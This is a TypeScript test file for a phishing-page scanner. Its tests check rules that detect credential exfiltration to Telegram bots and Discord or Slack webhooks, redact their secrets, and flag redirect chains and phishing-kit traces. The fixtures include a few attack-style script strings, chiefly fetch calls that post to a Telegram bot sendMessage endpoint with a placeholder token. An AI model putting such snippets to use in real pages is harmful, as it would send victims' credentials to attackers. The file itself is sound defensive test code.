import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { exfilEndpoints, kitTraces, openRedirectChain, tdsChain } from '../shared/pageRules/network';
import { exfilHits, matchExfil } from '../shared/pageRules/exfil';
import { redactExfil } from '../shared/pageRules/catalogue/exfil';
import { CREDENTIAL_GROUP } from '../shared/pageAnalysis';
import { inline, pageCapture as capture, pageCtx as ctx, pageForm as form } from './fixtures/sandbox';

const TOKEN = '1234567890:AAEexampleexampleexampleexampleexam';
const SECRET = TOKEN.split(':')[1];

describe('page rules: exfiltration endpoints', () => {
  it('a password form whose script posts to a Telegram bot is high, and the token is redacted', () => {
    const s = exfilEndpoints(ctx(capture({ forms: [form()] }), [inline(`fetch('https://api.telegram.org/bot${TOKEN}/sendMessage', {method:'POST'})`)]));
    assert.equal(s[0].id, 'sandbox-exfil-endpoint');
    assert.equal(s[0].severity, 'high');
    assert.equal(s[0].group, CREDENTIAL_GROUP);
    assert.ok(!JSON.stringify(s).includes(SECRET), 'the bot token never reaches the finding');
    assert.match(s[0].evidence![0], /inline script 1: https:\/\/api\.telegram\.org\/bot1234567890:\[token removed\]\/sendMessage/);
  });

  it('a Telegram URL built by concatenation is still found, with the token removed', () => {
    const hits = exfilHits(ctx(capture({ forms: [form()] }), [inline(`var t='${TOKEN}'; fetch('https://api.telegram.org/bot' + t + '/sendMessage')`)]));
    assert.equal(hits.length, 1);
    assert.equal(hits[0].url, 'https://api.telegram.org/bot1234567890:[token removed]/');
    assert.ok(!JSON.stringify(hits).includes(SECRET));
  });

  it('a request the browser made to a Discord webhook is observed, and the webhook secret is removed', () => {
    const url = 'https://discord.com/api/webhooks/123456789012345678/AbCdEfGhIjKlMnOpQrStUvWxYz0123456789';
    const s = exfilEndpoints(ctx(capture({ forms: [form()], requests: [{ url, host: 'discord.com', type: 'xhr', method: 'POST', status: 204 }] })));
    assert.equal(s[0].severity, 'high');
    assert.match(s[0].detail!, /contacted it while loading/);
    assert.ok(!JSON.stringify(s).includes('AbCdEfGhIjKl'));
    assert.match(s[0].evidence![0], /^POST request \(xhr\): https:\/\/discord\.com\/api\/webhooks\/123456789012345678\/\[token removed\]$/);
  });

  it('a contact form on Formspree without credential fields is low', () => {
    const s = exfilEndpoints(ctx(capture({ forms: [form({ hasPassword: false, hasEmail: true, crossSite: true, actionUrl: 'https://formspree.io/f/abc', actionHost: 'formspree.io' })] })));
    assert.equal(s[0].severity, 'low');
    assert.equal(s[0].group, undefined);
  });

  it('a Telegram bot only named in a page without credential fields (a tutorial) is low; a link to t.me is nothing', () => {
    const tut = exfilEndpoints(ctx(capture(), [inline(`// example: https://api.telegram.org/bot${TOKEN}/getMe`)]));
    assert.equal(tut[0].severity, 'low');
    assert.deepEqual(exfilEndpoints(ctx(capture({ requests: [{ url: 'https://t.me/channel', host: 't.me', type: 'document', method: 'GET', status: 200 }] }))), []);
    assert.equal(matchExfil('https://api.telegram.org/file/bot/x'), null, 'the Bot API path must carry a bot id and token');
    assert.equal(matchExfil('not a url'), null);
  });

  it('redacts Slack webhook secrets too', () => {
    assert.equal(redactExfil('https://hooks.slack.com/services/T0000/B0000/XXXXXXXXXXXXXXXXXXXXXXXX'), 'https://hooks.slack.com/services/T0000/B0000/[secret removed]');
  });
});

describe('page rules: open redirectors, TDS chains and kit traces', () => {
  it('a chain through google.com/url ending elsewhere is medium; a Google page itself is nothing', () => {
    const c = capture({ finalUrl: 'https://evil.example.org/x', requestedUrl: 'https://www.google.com/url?q=https://evil.example.org/x', documents: [{ url: 'https://www.google.com/url?q=https://evil.example.org/x', status: 302 }, { url: 'https://evil.example.org/x', status: 200 }] });
    const s = openRedirectChain(ctx(c));
    assert.equal(s[0].id, 'sandbox-open-redirect');
    assert.equal(s[0].severity, 'medium');
    const own = capture({ finalUrl: 'https://www.google.com/search?q=x', requestedUrl: 'https://www.google.com/url?q=https://www.google.com/search', documents: [] });
    assert.deepEqual(openRedirectChain(ctx(own)), []);
    const noTarget = capture({ finalUrl: 'https://evil.example.org/x', requestedUrl: 'https://www.google.com/url', documents: [] });
    assert.deepEqual(openRedirectChain(ctx(noTarget)), [], 'a redirector URL without a target is not abuse');
  });

  it('a chain through five sites is medium, three sites without a TDS path is nothing', () => {
    const hop = (h: string, path = '/') => ({ url: `https://${h}${path}`, status: 302 });
    const five = tdsChain(ctx(capture({ documents: [hop('a.example'), hop('b.example'), hop('c.example'), hop('d.example'), hop('e.example')] })));
    assert.equal(five[0].severity, 'medium');
    assert.deepEqual(tdsChain(ctx(capture({ documents: [hop('a.example'), hop('b.example'), hop('c.example')] }))), []);
    const tds = tdsChain(ctx(capture({ documents: [hop('a.example'), hop('t.example', '/a1b2c3d4?sub_id=7'), hop('c.example')] })));
    assert.equal(tds[0].severity, 'medium');
    assert.deepEqual(tdsChain(ctx(capture({ documents: [{ url: 'garbage', status: null }] }))), [], 'unparseable hops never throw');
  });

  it('kit endpoints on a credential form are low; a directory listing is medium; an ordinary form is nothing', () => {
    assert.equal(kitTraces(ctx(capture({ forms: [form({ actionPath: '/next.php' })] })))[0].severity, 'low');
    assert.equal(kitTraces(ctx(capture({ text: 'Index of /\nName Last modified Size\noffice365.zip 2026-10-01 4.2 MB' })))[0].severity, 'medium');
    assert.deepEqual(kitTraces(ctx(capture({ forms: [form({ actionPath: '/account/signin' })] }))), []);
    assert.deepEqual(kitTraces(ctx(capture({ forms: [form({ hasPassword: false, actionPath: '/subscribe.php' })] }))), []);
  });
});
